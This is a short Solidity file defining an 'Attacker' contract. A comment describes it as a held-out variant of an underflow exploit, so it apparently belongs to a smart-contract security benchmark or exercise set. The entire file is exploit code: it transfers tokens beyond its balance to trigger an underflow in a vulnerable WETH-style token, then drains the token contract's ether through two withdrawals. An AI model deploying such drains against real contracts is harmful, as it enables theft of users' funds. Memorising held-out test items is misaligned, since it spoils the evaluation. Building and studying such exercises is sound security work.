// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IWeth {
    function transfer(address to, uint256 amount) external returns (bool);
    function withdraw(uint256 amount) external;
}

/// Held-out variant: underflow by a large amount, then withdraw in two halves.
contract Attacker {
    IWeth immutable weth;

    constructor(address t) payable { weth = IWeth(t); }

    function attack() external {
        weth.transfer(address(0xbeef), 7 ether);
        uint256 half = address(weth).balance / 2;
        weth.withdraw(half);
        weth.withdraw(half);
    }

    receive() external payable {}
}
